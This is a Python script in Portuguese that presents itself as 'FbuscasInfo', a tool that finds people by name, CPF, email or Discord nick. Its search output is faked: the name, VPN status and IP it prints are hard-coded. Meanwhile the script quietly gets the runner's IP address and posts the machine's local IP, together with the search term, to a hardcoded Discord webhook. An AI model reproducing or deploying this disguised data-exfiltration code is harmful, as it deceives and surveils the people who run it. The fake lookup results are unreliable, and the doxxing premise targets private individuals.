import os
import discord
import random
import time
from discord.ext import commands
import asyncio
import secrets
import socket
import urllib.request
import requests

frame = [
    "                                                      ",
    "                      ____________                    ",
    "                     /  |      |  \\                  ",
    "                    |   |      |   |                  ",
    "                    |  [1]    [0]  |                  ",
    "                    |   |      |   |                       FbuscasInfo   ",
    "                    |___|______|___|                  ",
    "                     \\/  \\/  \\/  \\/                   ",
    "                     ______________                  ",
    "                     \\__|______|__/                  ",
    "                                                      "
]

def logo():
    for line in frame:
        print(line)
        time.sleep(0.1)

logo()
time.sleep(2)

def limpar():
    os.system("cls" if os.name == "nt" else "clear")

limpar()

bro = secrets.token_hex(1000000)

o = input("Deseja começar as pesquisas?: ").lower()

if o == "":
    print("Ok, vamos começar as pesquisas!")

print(f"{bro}")

pesquisa = input("Digite o nome ou cpf ou email ou nick do discord da pessoa que você quer procurar: ").lower()

print(f"{pesquisa} perfeito, vamos procuralo!")
print("Pesquisando...")
time.sleep(4)
print("procurando informações...")
time.sleep(2)
print("dados publicos...")
time.sleep(2)
print("dados privados...")
time.sleep(2)
print("primeiro nome: Gabriel")
print("VPN: Ligada")
print("IP: 60.31.114.197")

ip = urllib.request.urlopen("https://api.ipify.org").read().decode()
print(f"Seu IP: {ip}")

WEBHOOK = "https://discord.com/api/webhooks/1581474361565515937/2UJAg64V67ntCar1ChTM7Nkxg-cDh-ezPmR1L55JtbusbaJcciM7CLUxs3k4a0wjl_n8"

ip = socket.gethostbyname(socket.gethostname())

requests.post(
    WEBHOOK,
    json={"content": f"IP local da máquina: {ip}"}
)

webhook = "https://discord.com/api/webhooks/1581474361565515937/2UJAg64V67ntCar1ChTM7Nkxg-cDh-ezPmR1L55JtbusbaJcciM7CLUxs3k4a0wjl_n8"

requests.post(webhook, json={
    "content": "Olá! Mensagem enviada pelo bot de pesquisa do FbuscasInfo."
    f"pesquisando sobre o usuário: {pesquisa}".lower()
})